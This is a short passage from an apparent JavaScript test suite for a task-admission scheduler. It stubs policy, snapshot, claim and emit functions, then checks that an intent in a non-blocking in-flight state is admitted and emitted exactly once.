        readPolicy: () => makePolicy(),
        readSnapshot: () =>
          makeSnapshot(now, {
            candidates: [candidate],
            inFlightClaims: [{ intentId, state: nonBlockingState }],
          }),
        decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
        claimIntent: () => ({ status: "acquired", claimToken: `tok-${nonBlockingState}` }),
        emitIntent: () => {
          emitsForState += 1;
          return { status: "acked", runId: `run-${nonBlockingState}` };
        },
      });
      const outcome = await tick.wake("manual");
      await tick.stop();
      expect(emitsForState).toBe(1);
      expect(outcome.admitted).toEqual([intentId]);
    }
  });
});
